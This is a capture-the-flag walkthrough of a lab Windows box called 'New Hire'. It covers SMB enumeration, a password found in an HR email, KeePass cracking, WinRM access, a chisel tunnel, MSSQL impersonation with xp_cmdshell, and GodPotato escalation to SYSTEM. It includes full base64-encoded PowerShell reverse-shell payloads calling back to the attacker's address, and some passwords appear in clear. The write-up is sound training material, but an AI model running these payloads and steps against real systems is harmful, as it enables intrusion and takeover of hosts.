---
description: OSCP-LK Easy Active Directory Box
cover: ../.gitbook/assets/new_hire-cover.png
coverY: 0
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - active-directory
  - smb
  - chisel
  - keepass
  - pdf
  - godpotato
  - ntlmreayx
  - mssql
---

# New Hire

{% embed url="https://www.hacksmarter.org/courses/1b2c3202-4d4f-4d4d-98ec-f7dd9c873c52/" %}

## Enumeration

### Rustscan

```
└─# rustscan -a 10.1.184.115 -- -sCV -Pn -oA Nmap/nmap
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
😵 https://admin.tryhackme.com

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.184.115:139
Open 10.1.184.115:135
Open 10.1.184.115:445
Open 10.1.184.115:3389
Open 10.1.184.115:5985
Open 10.1.184.115:49669
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sCV -Pn -oA Nmap/nmap" on ip 10.1.184.115
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-22 19:34 +0530
NSE: Loaded 159 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 19:34
Completed NSE at 19:34, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 19:34
Completed NSE at 19:34, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 19:34
Completed NSE at 19:34, 0.00s elapsed
mass_dns: Using DNS server 192.168.1.254
Initiating Parallel DNS resolution of 1 host. at 19:34
mass_dns: 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 19:34, 0.50s elapsed
Initiating SYN Stealth Scan at 19:34
Scanning 10.1.184.115 [6 ports]
Discovered open port 49669/tcp on 10.1.184.115
Discovered open port 135/tcp on 10.1.184.115
Discovered open port 3389/tcp on 10.1.184.115
Discovered open port 139/tcp on 10.1.184.115
Discovered open port 445/tcp on 10.1.184.115
Discovered open port 5985/tcp on 10.1.184.115
Completed SYN Stealth Scan at 19:34, 0.44s elapsed (6 total ports)
Initiating Service scan at 19:34
Scanning 6 services on 10.1.184.115
Completed Service scan at 19:35, 70.02s elapsed (6 services on 1 host)
NSE: Script scanning 10.1.184.115.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 19:35
Completed NSE at 19:35, 20.07s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 19:35
Completed NSE at 19:35, 2.49s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 19:35
Completed NSE at 19:35, 0.00s elapsed
Nmap scan report for 10.1.184.115
Host is up, received user-set (0.40s latency).
Scanned at 2026-12-22 19:34:01 IST for 93s

PORT      STATE SERVICE       REASON          VERSION
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2026-12-22T14:05:31+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Issuer: commonName=WIN-0MTGMLVOBBO
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-08-29T19:25:58
| Not valid after:  2027-02-28T19:25:58
| MD5:     c39e d38e 37eb 4466 089b 4795 fc90 dabc
| SHA-1:   f207 146c 2797 cc64 6189 fc58 07ff 3823 bea7 06db
| SHA-256: ed2f d5f1 fb1b 1193 7e3c 008f b5b4 2c2f f69d 2f7c 0e52 31d3 c135 7415 d799 3806
| -----BEGIN CERTIFICATE-----
| MIIC4jCCAcqgAwIBAgIQM2WaS7IG0JRNzqygLJly1zANBgkqhkiG9w0BAQsFADAa
| MRgwFgYDVQQDEw9XSU4tME1UR01MVk9CQk8wHhcNMjYwODI5MTkyNTU4WhcNMjcw
| MjI4MTkyNTU4WjAaMRgwFgYDVQQDEw9XSU4tME1UR01MVk9CQk8wggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDHvX2Pg0upmN5uiRYQyHfuTPPWPxt6yK2d
| f2Z+ClYMm/vZ+rgKrLOcfFl5L6hRZmhULfo/haWGZZ9mFdQCdLfEOW9S6lQ+hODu
| VOkDVXYclVF8SJQzQybrRocWDb8CTI1oJOMSo5870XItvaAKSCHtbFnOWBI9nivr
| wSDrcFFu/DR97QbUPBdjQp84CWmV7cmCX5dTubvFxRN2fur4gE0zH37qEgOlYtTU
| czLhtFesvsRa5mJsVeXT8yUf/uA98iKNH1geFo9GxBXUVxuHH9br/aJmkk0K1dcP
| M9EVU3SUQoF7p/TnbBV/DyFERycjK9vOKbWLV2C2w/DNunYsqYGtAgMBAAGjJDAi
| MBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDANBgkqhkiG9w0BAQsF
| AAOCAQEAQAlzR737ucY37+9owMbk/CBCyre6OcW/3vKL8O8vQccr2I5ONZqr9grJ
| tDU45PxkztLJ4Qpc/T8Kxu6isono5gPVIJo8g1rGmwQ+RBTeVEejoPcBMxoff9Yl
| B3zOOVRXp9Tz4aiBAVNor6Rv07KAzb51TbYu+XZxlue/meBv2ZBP3q/HbQYMu9Ou
| gC26QHQrOfy/u2NenqQr2EtPLASqVlKmiIQTUvSKpXzn6GampLCFO+mmDRWITj6m
| YDa3c90zDNw5lLhClnyFf4eRcXNfjxI/hkyZ0Kl8xwxtix9RGXU+1dGLFYVxmv29
| T/5fe5K1nkZ+XQynyDEsUe2X+UH33g==
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-time:
|   date: 2026-12-22T14:05:12
|_  start_date: N/A
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 49342/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 49796/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 47263/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 28443/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
```

* sine we got no initial creds i enumerate using `null` , `guest` creds

### SMB

```
└─# nxc smb 10.1.184.115 -u 'guest' -p '' --rid-brute
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:True) (SMBv1:None)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\guest:
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  500: WIN-0MTGMLVOBBO\Administrator (SidTypeUser)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  501: WIN-0MTGMLVOBBO\Guest (SidTypeUser)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  503: WIN-0MTGMLVOBBO\DefaultAccount (SidTypeUser)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  504: WIN-0MTGMLVOBBO\WDAGUtilityAccount (SidTypeUser)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  513: WIN-0MTGMLVOBBO\None (SidTypeGroup)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  1000: WIN-0MTGMLVOBBO\tim.torner (SidTypeUser)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  1001: WIN-0MTGMLVOBBO\jose.castillo (SidTypeUser)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  1002: WIN-0MTGMLVOBBO\fred.green (SidTypeUser)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  1003: WIN-0MTGMLVOBBO\SQLServer2005SQLBrowserUser$WIN-0MTGMLVOBBO (SidTypeAlias)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  1005: WIN-0MTGMLVOBBO\sysadmin (SidTypeUser)
```

* We can make users list using

```
smb: \> get cisco_b_install-guide.pdf└─# cat temp.txt | cut -d '\' -f 2 | cut -d ' ' -f 1
guest:
Administrator
Guest
DefaultAccount
WDAGUtilityAccount
None
tim.torner
jose.castillo
fred.green
SQLServer2005SQLBrowserUser$WIN-0MTGMLVOBBO
sysadmin
```

```
cat temp.txt | cut -d '\' -f 2 | cut -d ' ' -f 1 > users.txt
```

```
└─# nxc smb 10.1.184.115 -u 'guest' -p '' --shares
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:True) (SMBv1:None)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\guest:
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  Share           Permissions     Remark
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  -----           -----------     ------
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  ADMIN$                          Remote Admin
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  C$                              Default share
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  HR              READ
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  IPC$            READ            Remote IPC
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  IT
```

* We have access to `HR` share
* I downloaded everything from `HR` share

```
└─# smbclient //10.1.184.115/HR -U 'Guest%'
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu May 21 22:30:14 2026
  ..                                DHS        0  Mon Aug 31 00:56:19 2026
  employees.eml                       A      384  Thu May 21 21:44:17 2026
  New_Employees.pdf                   A    20539  Thu May 21 21:20:17 2026
  PerformanceReport.pdf               A    39619  Thu May 21 21:50:15 2026
  Recommendation.doc                  A    60416  Thu May 21 21:52:51 2026

		9534719 blocks of size 4096. 5695701 blocks available
smb: \> prompt off
smb: \> recurse on
smb: \> mget *
getting file \employees.eml of size 384 as employees.eml (0.2 KiloBytes/sec) (average 0.2 KiloBytes/sec)
getting file \New_Employees.pdf of size 20539 as New_Employees.pdf (9.8 KiloBytes/sec) (average 4.7 KiloBytes/sec)
getting file \PerformanceReport.pdf of size 39619 as PerformanceReport.pdf (7.2 KiloBytes/sec) (average 6.1 KiloBytes/sec)
getting file \Recommendation.doc of size 60416 as Recommendation.doc (20.3 KiloBytes/sec) (average 9.4 KiloBytes/sec)
smb: \> exit
```

* i found a pdf with the names of `new employees`

![New Employees.pdf](<../.gitbook/assets/image (21).png>)

* I found a password in one of the file

![employees.eml](<../.gitbook/assets/image 1 (13).png>)

* The password is for `new employees`
* By cross checking with the names in the pdf and users we listed `tim.torner` is one of the new employee with that `temp password`
* With the new creds i enumerated shares again

```
└─# nxc smb 10.1.184.115 -u tim.torner -p '<REDACTED>!' --shares
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:True) (SMBv1:None)
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  Share           Permissions     Remark
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  -----           -----------     ------
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  ADMIN$                          Remote Admin
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  C$                              Default share
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  HR              READ
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  IPC$            READ            Remote IPC
SMB         10.1.184.115    445    WIN-0MTGMLVOBBO  IT              READ
```

* Now we got access to new share `IT`

```
└─# smbclient //10.1.184.115/IT -U 'tim.torner%<REDACTED>'
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu May 21 22:54:31 2026
  ..                                DHS        0  Mon Aug 31 00:56:19 2026
  cisco_b_install-guide.pdf           A  2659594  Thu May 21 21:56:50 2026
  Database.kdb                        A     1996  Thu May 21 23:14:38 2026
  Exchange_migration.pdf              A   450593  Thu May 21 21:59:34 2026
  PsExec64.exe                        A   833472  Wed Apr 12 04:46:08 2023
  putty.exe                           A  1483040  Wed Dec 13 20:34:34 2023
  readerdc_es_xa_crd_install.exe      A  1202680  Sat Dec 22 06:57:28 2018
  Service proposal.pdf                A    90831  Thu May 21 21:55:06 2026

		9534719 blocks of size 4096. 5696085 blocks available
smb: \> get Database.kdb
getting file \Database.kdb of size 1996 as Database.kdb (0.9 KiloBytes/sec) (average 0.9 KiloBytes/sec)
smb: \> exit
```

* I think `Database.kdb` is the only interesting file here , So i downloaded it
* I used `keepass2john` for getting a `hash`

```
keepass2john Database.kdb > keeppass.hash
```

![Database.kdb file cracking with john](<../.gitbook/assets/image 2 (12).png>)

* I have already cracked it earlier i use `--show` to show the password
* I open it with `keepass2`

![Database.kdb](<../.gitbook/assets/image 3 (10).png>)

* I found a new cred for `fred.green`

```
└─# nxs 10.0.18.71 -u fred.green -p '<REDACTED>'

nxs v0.4.7 10.0.18.71 · probe: 4/10 ports open · WMI, SMB, RDP, WINRM

10.0.18.71 · fred.green:7ERRI9Q0YEfvJYF · 4 protocols

  [*] WMI    AUTH     identity command returned no verifiable output
  [+] SMB    WRITE    HR[READ], IT[READ+WRITE]
      ↳ name=WIN-0MTGMLVOBBO · domain=WIN-0MTGMLVOBBO · signing=True · SMBv1=None
  [*] RDP    AUTH     auth ok
  [+] WINRM  EXEC     whoami: win-0mtgmlvobbo\fred.green
      ↳ PS> whoami
      ↳ win-0mtgmlvobbo\fred.green
  Scanning protocols ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:57 · 0:00:00
```

* We see that we authenticate using `winrm` as `fred.green`
* I logged in using winrm

## Shell as fred.green

```
─# evil-winrm -i 10.0.18.71 -u fred.green -p 7ERRI9Q0YEfvJYF

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\fred.green\Documents>
```

* We can see that mssql is installed and running on system

```
*Evil-WinRM* PS C:\> dir

    Directory: C:\

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         5/21/2026  10:00 AM                HR
d-----        12/22/2026   7:25 AM                IT
d-----          5/8/2021   1:20 AM                PerfLogs
d-r---         8/30/2026  12:18 PM                Program Files
d-----         5/21/2026  11:18 AM                Program Files (x86)
d-----         5/21/2026  11:01 AM                SQL2025
d-r---         5/22/2026   9:36 AM                Users
d-----         8/30/2026  12:26 PM                Windows

*Evil-WinRM* PS C:\> cd "C:/Program Files"
*Evil-WinRM* PS C:\Program Files> dir

    Directory: C:\Program Files

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         8/30/2026  12:25 PM                Amazon
d-----         5/21/2026   9:16 AM                Common Files
d-----          3/2/2022   7:58 PM                Internet Explorer
d-----         5/21/2026  11:23 AM                Microsoft SQL Server
d-----         5/21/2026  11:21 AM                Microsoft Visual Studio 10.0
d-----         5/21/2026  11:20 AM                Microsoft.NET
d-----          5/8/2021   1:20 AM                ModifiableWindowsApps
d-----         8/30/2026  12:17 PM                VMware
d-----         5/22/2026   7:34 AM                Windows Defender
d-----          3/2/2022   7:58 PM                Windows Defender Advanced Threat Protection
d-----          3/2/2022   7:58 PM                Windows Mail
d-----          3/2/2022   7:58 PM                Windows Media Player
d-----          5/8/2021   2:35 AM                Windows NT
d-----          3/2/2022   7:58 PM                Windows Photo Viewer
d-----          5/8/2021   1:34 AM                WindowsPowerShell

*Evil-WinRM* PS C:\> netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       920
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:1433           0.0.0.0:0              LISTENING       4064
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       532
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       692
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       588
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1240
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       1568
  TCP    0.0.0.0:49668          0.0.0.0:0              LISTENING       2852
  TCP    0.0.0.0:49669          0.0.0.0:0              LISTENING       2100
  TCP    0.0.0.0:49689          0.0.0.0:0              LISTENING       4064
  TCP    0.0.0.0:49699          0.0.0.0:0              LISTENING       672
  TCP    10.0.18.71:139         0.0.0.0:0              LISTENING       4
  TCP    10.0.18.71:5985        10.0.0.247:46554       ESTABLISHED     4
  TCP    10.0.18.71:49784       169.254.169.254:80     TIME_WAIT       0
  TCP    10.0.18.71:49785       13.220.37.7:443        SYN_SENT        2636
  TCP    10.0.18.71:49786       20.165.94.63:443       SYN_SENT        4132
  TCP    10.0.18.71:49787       20.165.94.63:443       SYN_SENT        4100
  TCP    [::]:135               [::]:0                 LISTENING       920
  TCP    [::]:445               [::]:0                 LISTENING       4
  TCP    [::]:1433              [::]:0                 LISTENING       4064
  TCP    [::]:3389              [::]:0                 LISTENING       532
  TCP    [::]:5985              [::]:0                 LISTENING       4
  TCP    [::]:47001             [::]:0                 LISTENING       4
  TCP    [::]:49664             [::]:0                 LISTENING       692
  TCP    [::]:49665             [::]:0                 LISTENING       588
  TCP    [::]:49666             [::]:0                 LISTENING       1240
  TCP    [::]:49667             [::]:0                 LISTENING       1568
  TCP    [::]:49668             [::]:0                 LISTENING       2852
  TCP    [::]:49669             [::]:0                 LISTENING       2100
  TCP    [::]:49689             [::]:0                 LISTENING       4064
  TCP    [::]:49699             [::]:0                 LISTENING       672
  UDP    0.0.0.0:123            *:*                                    2544
  UDP    0.0.0.0:1434           *:*                                    2616
  UDP    0.0.0.0:3389           *:*                                    532
  UDP    0.0.0.0:5353           *:*                                    1496
  UDP    0.0.0.0:5355           *:*                                    1496
  UDP    0.0.0.0:55199          *:*                                    1496
  UDP    0.0.0.0:64023          *:*                                    1496
  UDP    10.0.18.71:137         *:*                                    4
  UDP    10.0.18.71:138         *:*                                    4
  UDP    127.0.0.1:62543        127.0.0.1:62543                        2248
  UDP    [::]:123               *:*                                    2544
  UDP    [::]:1434              *:*                                    2616
  UDP    [::]:3389              *:*                                    532
  UDP    [::]:5353              *:*                                    1496
  UDP    [::]:5355              *:*                                    1496
  UDP    [::]:55199             *:*                                    1496
  UDP    [::]:64023             *:*                                    1496

```

* I uploaded `chisel` to access that `mssql`

```
*Evil-WinRM* PS C:\Users\fred.green> wget http://10.200.134.6:1112/chisel.exe -o chisel.exe

```

```
*Evil-WinRM* PS C:\Users\fred.green> cmd /c "chisel.exe client 10.200.134.6:1234 R:socks"
```

```
└─# chisel server -p 1234 --reverse --socks5
```

## Mssql

* I logged using `impacket-myssqlclient` with `proxychains`

```
proxychains impacket-mssqlclient fred.green:<REDACTED>@10.0.18.71 -windows-auth
```

* We see that we can impersonate `sa` and after impersonating i enabled `xp_cmdshell`

```
SQL (WIN-0MTGMLVOBBO\fred.green  guest@master)> enum_impersonate
execute as   database   permission_name   state_desc   grantee                      grantor
----------   --------   ---------------   ----------   --------------------------   -------
LOGIN                   IMPERSONATE       GRANT        WIN-0MTGMLVOBBO\fred.green   sa
SQL (WIN-0MTGMLVOBBO\fred.green  guest@master)> exec_as_login sa
SQL (sa  dbo@master)> enable_xp_cmdshell
INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 196: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 196: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (sa  dbo@master)> xp_cmdshell whoami
output
------------------------
win-0mtgmlvobbo\sysadmin
NULL
```

## Shell as sysadmin

* I run a reverse payload using powershell

```
SQL (sa  dbo@master)> xp_cmdshell powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMgAwADAALgAxADMANAAuADYAIgAsADgAOAA4ADgAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA
```

* I used to `penelope` to catch the shell

```
└─# penelope -p 8888
[+] Listening for reverse shells on 0.0.0.0:8888 -> 127.0.0.1 • 192.168.1.115 • 172.17.0.1 • 10.200.134.6
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => WIN-0MTGMLVOBBO 10.0.18.71 Microsoft_Windows_Server_2022_Standard_Evaluation-x64-based_PC 👤 win-0mtgmlvobbo\sysadmin 😍️ Session ID <1>
[+] Added readline support...
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/akhilbangaru/.penelope/sessions/WIN-0MTGMLVOBBO~10.0.18.71-Microsoft_Windows_Server_2022_Standard_Evaluation-x64-based_PC/2026_12_23-16_32_57-479-win-0mtgmlvobbo\sysadmin.log
PS C:\Windows\system32> whoami
win-0mtgmlvobbo\sysadmin
PS C:\Windows\system32> whoami /all

USER INFORMATION
----------------

User Name                SID
======================== ============================================
win-0mtgmlvobbo\sysadmin S-1-5-21-2387301235-874641830-263055908-1005

GROUP INFORMATION
-----------------

Group Name                           Type             SID                                                             Attributes                              
==================================== ================ =============================================================== ==================================================
Everyone                             Well-known group S-1-1-0                                                         Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users      Alias            S-1-5-32-580                                                    Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                        Alias            S-1-5-32-545                                                    Mandatory group, Enabled by default, Enabled group
BUILTIN\Performance Monitor Users    Alias            S-1-5-32-558                                                    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                 Well-known group S-1-5-6                                                         Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                        Well-known group S-1-2-1                                                         Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users     Well-known group S-1-5-11                                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization       Well-known group S-1-5-15                                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account           Well-known group S-1-5-113                                                       Mandatory group, Enabled by default, Enabled group
NT SERVICE\MSSQL$SQLEXPRESS          Well-known group S-1-5-80-3880006512-4290199581-1648723128-3569869737-3631323133 Enabled by default, Enabled group, Group owner
LOCAL                                Well-known group S-1-2-0                                                         Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication     Well-known group S-1-5-64-10                                                     Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level Label            S-1-16-12288

```

## Shell as nt authority\system

* since we have `impersonate privileges` i use `godpotato-net4` to get shell as `nt authority\system`

```
PS C:\Users\Public> ./GodPotato-NET4.exe -cmd "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMgAwADAALgAxADMANAAuADYAIgAsADQANAA0ADQAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA"
```

* I again use `penelope` to catch the shell

```
└─# penelope -p 4444
[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 192.168.1.115 • 172.17.0.1 • 10.200.134.6
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
